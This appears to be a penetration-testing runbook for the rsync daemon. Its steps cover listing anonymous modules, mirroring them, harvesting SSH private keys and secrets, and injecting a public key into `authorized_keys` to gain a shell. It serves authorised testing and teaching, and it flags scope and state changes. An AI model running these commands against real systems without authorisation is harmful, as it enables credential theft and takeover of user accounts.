> **Purpose:** Rsync is a file-synchronisation daemon that often runs with no authentication at all. A writable or world-readable module is a direct file-read primitive, and a module that maps to a home directory hands you `~/.ssh`. Find the module, list it, mirror it, and look for keys before you look for an exploit.

## Detect Rsync

### Step 01 — Probe TCP 873

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
sudo nmap -sV -p873 <TARGET_IP>
nc -nv <TARGET_IP> 873
```

**Look for:** `873/tcp open`, the banner `@RSYNCD: 31.0`, and a version string.
**Decision:** the daemon answers → Step 02. Port filtered but 873 appears in a scan from the pivot → run it from there.
**Next:** Step 02.
**Common mistake:** expecting the rsync daemon to speak the rsync protocol on the same port as an SSH tunnel. 873 is the daemon; `rsync` over SSH uses 22 and is a different path.
**Evidence:** the port state, banner, and daemon version.

## Anonymous access

### Step 02 — List the modules

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nc -nv <TARGET_IP> 873
```

```text
#list
```

```bash
rsync rsync://<TARGET_IP>/
rsync -av --list-only rsync://<TARGET_IP>/<SHARE_NAME>
```

**Look for:** module names such as `backup`, `home`, `webroot`, `dev`, and any comment that says `Anonymous`.
**Decision:** a module is listed → Step 03. Only the daemon banner returns → the module list is restricted; guess common names or move on.
**Next:** Step 03.
**Common mistake:** closing the `nc` session before sending `#list`. The daemon waits for a line; type it and press Enter.
**Evidence:** the module list and the daemon greeting.

### Step 03 — Mirror a readable module

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
rsync -av --list-only rsync://<TARGET_IP>/<SHARE_NAME>
rsync -av rsync://<TARGET_IP>/<SHARE_NAME> ./loot_<SHARE_NAME>/
rsync -av rsync://<TARGET_IP>/<SHARE_NAME>/ ./loot_<SHARE_NAME>/
find ./loot_<SHARE_NAME> -type f | head -50
```

**Look for:** a completed mirror, SSH keys, `.env` files, database dumps, and build scripts.
**Decision:** content arrives → Step 04. `auth failed` → the module needs a credential; try the username/password form in Step 05.
**Next:** Step 04.
**Common mistake:** omitting the trailing slash. `module` copies the directory itself; `module/` copies its contents, and the difference decides where your loot lands.
**Evidence:** the module name, file count, and the paths that matter.

### Step 04 — Harvest keys and secrets

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
grep -RIniE "password|passwd|secret|api[_-]?key|token" ./loot_<SHARE_NAME>/
find ./loot_<SHARE_NAME> -name "id_*" -o -name "*.pem" -o -name "*.key"
cat ./loot_<SHARE_NAME>/home/<USERNAME>/.ssh/id_rsa
```

**Look for:** a private key, a plaintext credential, a CI token, or a config that names another host.
**Decision:** a key appears → Step 06 (or the SSH page). A credential appears → reuse it. Nothing useful → keep the mirror as evidence and move on.
**Next:** Step 06.
**Common mistake:** copying a key without checking its permissions. Rsync preserves mode; `ssh` refuses a world-readable private key, so `chmod 600` the copy.
**Evidence:** the file path, the secret (redacted), and the source module.

## Exploit

### Step 05 — Authenticate to a protected module

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

**Prerequisites:** a username and password or a secrets file for the module. Rsync sends the password in a challenge-response, so a captured hash is not directly reusable as a plaintext.

```bash
rsync -av <USERNAME>@<TARGET_IP>::<SHARE_NAME>/ ./loot_<SHARE_NAME>/
rsync -av rsync://<USERNAME>@<TARGET_IP>/<SHARE_NAME>/ ./loot_<SHARE_NAME>/
rsync -av --password-file=<FILE> rsync://<USERNAME>@<TARGET_IP>/<SHARE_NAME>/ ./loot_<SHARE_NAME>/
```

**Look for:** a successful listing after authentication.
**Decision:** login works → Step 03 again with the credential. Denied → the module may accept only a specific source address; try from the pivot.
**Next:** Step 03.
**Common mistake:** putting the password on the command line. Use `--password-file` so it does not land in shell history or process listings.
**Evidence:** the module, the account, and the successful listing.

### Step 06 — Test write access and key injection

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** a writable module that maps to a user's home. This changes target state; confirm scope first.

```bash
ssh-keygen -t ed25519 -f ./rsync_key -N ""
rsync -av ./rsync_key.pub rsync://<TARGET_IP>/<SHARE_NAME>/home/<USERNAME>/.ssh/authorized_keys
ssh -i ./rsync_key <USERNAME>@<TARGET_IP>
```

**Look for:** the upload succeeds and SSH accepts the new key.
**Decision:** login works → you have a shell as that user. Upload denied → the module is read-only; use the harvested data instead.
**Next:** local enumeration.
**Common mistake:** overwriting an existing `authorized_keys` and locking the owner out. Append instead, or back up the original first.
**Evidence:** the module path, the uploaded key fingerprint, and the SSH login.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| 873 open | Send `#list` (Step 02) | Assume authentication is required |
| Module lists | Mirror it (Step 03) | Read one file and stop |
| SSH key in the module | Test it over SSH (Step 04) | Copy it world-readable |
| Module needs auth | Try known credentials (Step 05) | Brute-force without a lockout check |
| Module is writable | Consider key injection (Step 06) | Overwrite an existing key file |
| Read-only module | Harvest and reuse data | Force a write |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `@ERROR: Unknown module` | Wrong name or hidden list | Guess common module names |
| `auth failed` | Module requires a user | Use `user@host::module` |
| `connection refused` | Daemon bound to localhost | Tunnel or run from the pivot |
| `Permission denied` on write | Module is read-only | Record read access and move on |
| SSH rejects the key | Wrong permissions on the copy | `chmod 600` the private key |

## Evidence

- The daemon banner and module list.
- Every module mirrored, with file counts.
- Paths to keys and secrets (redacted).
- For write access: the uploaded file, its fingerprint, and the resulting login.

## References

- `man rsync`, `man rsyncd.conf`.
- Rsync project: <https://rsync.samba.org/>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `rsync` client. No daemon was contacted, so every step is **Documented**. Module permissions and write access are configuration dependent; Step 06 is **Advanced** and state-changing.
